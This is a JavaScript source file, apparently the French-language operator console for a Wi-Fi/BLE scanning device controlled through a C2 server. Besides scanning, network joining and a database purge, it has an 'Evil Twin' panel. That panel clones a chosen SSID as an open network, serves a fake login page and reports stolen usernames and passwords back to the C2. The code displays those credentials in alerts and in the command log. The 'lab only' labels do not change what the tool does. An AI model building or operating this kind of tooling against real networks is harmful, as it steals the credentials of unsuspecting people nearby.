// Vue Commandes : uniquement les fonctionnalités existantes (scan, état, intervalle,
// pause/reprise, evil twin lab, STA, purge) + console de suivi modulaire.
import { sendCommand, getAcks, clearData } from "../api.js";
import { on, state } from "../store.js";
import { esc, clock, num } from "../ui/dom.js";
import { toast } from "../ui/toast.js";
import { openJobConsole, reopenJobConsole, jobConsoleState } from "../ui/jobConsole.js";

export function mount(root, ctx) {
  root.innerHTML = `
    <div class="grid cols-2">
      <div class="card">
        <div class="card-head"><h2>Session de scan</h2></div>
        <div class="card-body stack">
          <div class="row">
            <button class="btn primary" data-cmd="scan">Scanner maintenant</button>
            <button class="btn" data-cmd="status">Demander l'état</button>
          </div>
          <div class="row">
            <input id="cm-interval" type="number" min="0" max="3600" step="30" placeholder="intervalle (s)" style="flex:1">
            <button class="btn" data-cmd="interval">Appliquer</button>
          </div>
          <p class="muted small">0 = continu, sinon 60 à 3600 s.</p>
        </div>
      </div>
      <div class="card">
        <div class="card-head"><h2>Radio</h2><span class="spacer"></span><span class="badge acc">F15</span></div>
        <div class="card-body stack">
          <div class="row">
            <button class="btn" data-cmd="pause">Pause</button>
            <button class="btn" data-cmd="resume">Reprendre</button>
          </div>
          <p class="muted small">« Pause » garde la radio au repos (scan suspendu) jusqu'à « Reprendre ». Tout travail en cours est arrêté par « Reprendre ».</p>
        </div>
      </div>
    </div>

    <div class="card">
      <div class="card-head">
        <h2>Evil Twin</h2><span class="spacer"></span><span class="badge warn">lab</span>
      </div>
      <div class="card-body stack">
        <div class="row">
          <input id="cm-evil" placeholder="SSID du réseau à cloner" style="flex:1;min-width:200px">
          <select id="cm-evil-dur" title="Durée">
            <option value="120">2 min</option>
            <option value="300">5 min</option>
            <option value="600" selected>10 min</option>
            <option value="1800">30 min</option>
          </select>
          <button class="btn danger" id="cm-evil-run">Lancer l'Evil Twin</button>
        </div>
        <p class="muted small">Crée un réseau ouvert au nom du SSID ciblé, sert une page de connexion factice et remonte les identifiants au C2. Usage laboratoire / matériel autorisé uniquement.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head"><h2>Connexion STA</h2></div>
      <div class="card-body stack">
        <div class="row">
          <input id="cm-ssid" placeholder="SSID à joindre" style="flex:1;min-width:160px">
          <input id="cm-pass" type="password" placeholder="mot de passe (vide = ouvert)" style="flex:1;min-width:160px">
          <button class="btn" data-cmd="sta">Rejoindre</button>
        </div>
        <p class="muted small">Suspend le scan le temps d'obtenir une IP, puis rend la main.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head">
        <h2>Données collectées</h2><span class="spacer"></span><span class="badge bad">destructif</span>
      </div>
      <div class="card-body stack">
        <div class="row">
          <span class="muted">Actuellement :</span>
          <span class="mono" id="cm-counts">—</span>
        </div>
        <div class="row">
          <label class="sr-only" for="cm-scope">Périmètre</label>
          <select id="cm-scope">
            <option value="captures">Captures (réseaux, observations, sessions)</option>
            <option value="commands">Journal des commandes</option>
            <option value="all">Tout effacer</option>
          </select>
          <input id="cm-confirm" type="text" placeholder="Tapez EFFACER pour confirmer" autocomplete="off" style="flex:1;min-width:220px">
          <button class="btn danger" id="cm-clear" disabled>Purger</button>
        </div>
        <p class="muted small">Suppression définitive en base SQLite. Les modules ne sont pas supprimés.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head"><h2>Journal des commandes</h2><span class="spacer"></span><span class="muted" id="cm-count"></span></div>
      <div class="card-body tight"><ul id="cm-log"></ul></div>
    </div>`;

  const pending = new Map(); // rid -> li
  const seen = new Set();
  let lastN = 0;

  /* ----------------------------- journal ----------------------------- */
  function logLine(kind, text, sub = "") {
    const li = document.createElement("li");
    li.className = `log-line ${kind}`;
    li.innerHTML = `<span class="ic">${kind === "ok" ? "✔" : kind === "bad" ? "✘" : "…"}</span>
      <span class="txt">${esc(text)}</span>
      ${sub ? `<span class="sub">${esc(sub)}</span>` : ""}`;
    return li;
  }

  function ackSummary(p) {
    if (p.cmd === "capture") return `capture ${p.ssid} : ${p.user} / ${p.pass}`;
    if (p.cmd === "job") return `travail ${p.job} ${p.ok === false ? "en erreur : " + (p.err || "?") : "terminé"}`;
    return `${p.cmd || "?"}${p.s != null ? " = " + p.s : ""}${p.err ? " — " + p.err : ""}`;
  }

  function renderAck(a) {
    const p = a.payload || {};
    const ok = p.ok !== false && !p.err;
    if (a.n != null) {
      if (seen.has(a.n)) return;
      seen.add(a.n);
      lastN = Math.max(lastN, a.n);
    }
    if (p.cmd === "capture") {
      toast({ title: "Identifiants capturés", sub: `${p.ssid} — ${p.user}`, kind: "bad", ttl: 9000 });
      document.getElementById("cm-log").prepend(logLine("bad", ackSummary(p), `${a.device} · ${clock(a.received_at)}`));
      return;
    }
    if (p.cmd === "job") {
      for (const [rid, li] of pending) {
        if (li.dataset.cmd === p.job) {
          li.className = `log-line ${ok ? "ok" : "bad"}`;
          li.querySelector(".ic").textContent = ok ? "✔" : "✘";
          li.querySelector(".sub").textContent = `${a.device} · terminé`;
          pending.delete(rid);
          break;
        }
      }
    }
    toast({ title: ok ? "Acquittement reçu" : "Commande en erreur", sub: `${a.device} — ${ackSummary(p)}`, kind: ok ? "ok" : "bad", ttl: 4000 });
  }

  async function send(cmd, extra = {}) {
    if (!state.deviceId) return toast({ title: "Aucun module", sub: "Sélectionnez un module.", kind: "warn" });
    const li = logLine("wait", `${cmd} → ${state.deviceId}`, "en attente");
    li.dataset.cmd = cmd;
    document.getElementById("cm-log").prepend(li);
    try {
      const { rid } = await sendCommand(state.deviceId, cmd, extra);
      li.querySelector(".txt").textContent = `${cmd} → ${state.deviceId} (rid ${rid})`;
      pending.set(rid, li);
      setTimeout(() => {
        if (pending.get(rid) === li) {
          pending.delete(rid);
          li.className = "log-line bad";
          li.querySelector(".ic").textContent = "✘";
          li.querySelector(".sub").textContent = "pas d'acquittement (30 s)";
        }
      }, 30000);
      return rid;
    } catch (e) {
      li.className = "log-line bad";
      li.querySelector(".ic").textContent = "✘";
      li.querySelector(".sub").textContent = e.message;
      return null;
    }
  }

  /* ----------------------------- actions ----------------------------- */
  root.querySelectorAll("[data-cmd]").forEach((b) => b.addEventListener("click", () => {
    const cmd = b.dataset.cmd;
    if (cmd === "interval") {
      const v = root.querySelector("#cm-interval").value;
      if (v === "") return toast({ title: "Intervalle manquant", kind: "warn" });
      send("interval", { s: Number(v) });
    } else if (cmd === "sta") {
      const ssid = root.querySelector("#cm-ssid").value.trim();
      const pass = root.querySelector("#cm-pass").value;
      if (!ssid) return toast({ title: "SSID manquant", kind: "warn" });
      send("sta", { ssid, pass });
    } else {
      send(cmd);
    }
  }));

  const evilBtn = root.querySelector("#cm-evil-run");
  function syncEvilButton() {
    const st = jobConsoleState();
    if (st.exists) {
      evilBtn.textContent = "Ouvrir le suivi";
      evilBtn.classList.remove("danger");
      evilBtn.classList.add("primary");
      evilBtn.title = `${st.title} — ${st.ended ? "terminé" : "en cours"}`;
    } else {
      evilBtn.textContent = "Lancer l'Evil Twin";
      evilBtn.classList.add("danger");
      evilBtn.classList.remove("primary");
      evilBtn.title = "Lab uniquement";
    }
    // Le travail est fini : solder la ligne « evil » du journal même si l'ack a été manqué par le flux.
    if (st.exists && st.ended) {
      for (const [rid, li] of pending) {
        if (li.dataset.cmd === st.job) {
          li.className = `log-line ${st.state === "ok" ? "ok" : "bad"}`;
          li.querySelector(".ic").textContent = st.state === "ok" ? "✔" : "✘";
          li.querySelector(".sub").textContent = "terminé";
          pending.delete(rid);
          break;
        }
      }
    }
  }
  evilBtn.addEventListener("click", async () => {
    if (jobConsoleState().exists) {          // un suivi existe : on l'ouvre, on ne relance pas
      reopenJobConsole();
      return;
    }
    const ssid = root.querySelector("#cm-evil").value.trim();
    const dur = Number(root.querySelector("#cm-evil-dur").value);
    if (!ssid) return toast({ title: "SSID cible manquant", kind: "warn" });
    if (!confirm(`Lancer l'Evil Twin sur « ${ssid} » ? (lab uniquement)`)) return;
    const rid = await send("evil", { ssid, dur });
    openJobConsole({
      job: "evil",
      title: `Evil Twin — ${ssid}`,
      subtitle: "Portail captif · usage laboratoire",
      device: state.deviceId,
      rid,
      fields: [["SSID cible", ssid], ["Durée", `${dur} s`], ["Module", state.deviceId]],
    });
    syncEvilButton();
  });

  /* ------------------------------ purge ------------------------------ */
  function renderCounts() {
    const c = state.summary?.counts;
    document.getElementById("cm-counts").textContent = c
      ? `${num(c.wifi)} Wi-Fi · ${num(c.ble)} BLE · ${num(c.sessions)} sessions · ${num(c.obs)} observations`
      : "—";
  }

  const confirmInput = document.getElementById("cm-confirm");
  const clearBtn = document.getElementById("cm-clear");
  confirmInput.addEventListener("input", () => {
    clearBtn.disabled = confirmInput.value.trim().toUpperCase() !== "EFFACER";
  });
  clearBtn.addEventListener("click", async () => {
    const scope = document.getElementById("cm-scope").value;
    if (confirmInput.value.trim().toUpperCase() !== "EFFACER") return;
    clearBtn.disabled = true;
    clearBtn.textContent = "Purge…";
    try {
      const res = await clearData(scope, "EFFACER");
      const total = Object.values(res.deleted || {}).reduce((a, b) => a + b, 0);
      toast({ title: "Données purgées", sub: `${num(total)} ligne(s) supprimée(s)`, kind: "ok" });
      lastN = 0; seen.clear();
      if (scope !== "captures") loadHistory();
      confirmInput.value = "";
      ctx.refresh?.();
    } catch (e) {
      toast({ title: "Purge refusée", sub: e.message, kind: "bad" });
    } finally {
      clearBtn.textContent = "Purger";
      clearBtn.disabled = confirmInput.value.trim().toUpperCase() !== "EFFACER";
    }
  });

  /* ---------------------------- historique ---------------------------- */
  async function loadHistory() {
    try {
      const acks = await getAcks(0);
      const list = acks.slice(0, 60).reverse();
      const host = document.getElementById("cm-log");
      host.innerHTML = "";
      for (const a of list) {
        seen.add(a.n);
        lastN = Math.max(lastN, a.n);
        const p = a.payload || {};
        const ok = p.ok !== false && !p.err;
        host.prepend(logLine(ok ? "ok" : "bad", ackSummary(p), `${a.device} · ${clock(a.received_at)}`));
      }
      document.getElementById("cm-count").textContent = `${acks.length} réponses`;
    } catch { /* serveur indisponible */ }
  }

  const offAck = on("ack", renderAck);
  const offSum = on("summary", renderCounts);
  const offJob = on("jobconsole", syncEvilButton);
  syncEvilButton();
  renderCounts();
  loadHistory();

  const poll = setInterval(async () => {
    if (state.stream === "open") return;
    try {
      const acks = await getAcks(lastN);
      for (const a of acks.slice().reverse()) renderAck(a);
    } catch { /* ignore */ }
  }, 6000);

  return { destroy() { offAck(); offSum(); offJob(); clearInterval(poll); }, refresh: loadHistory };
}
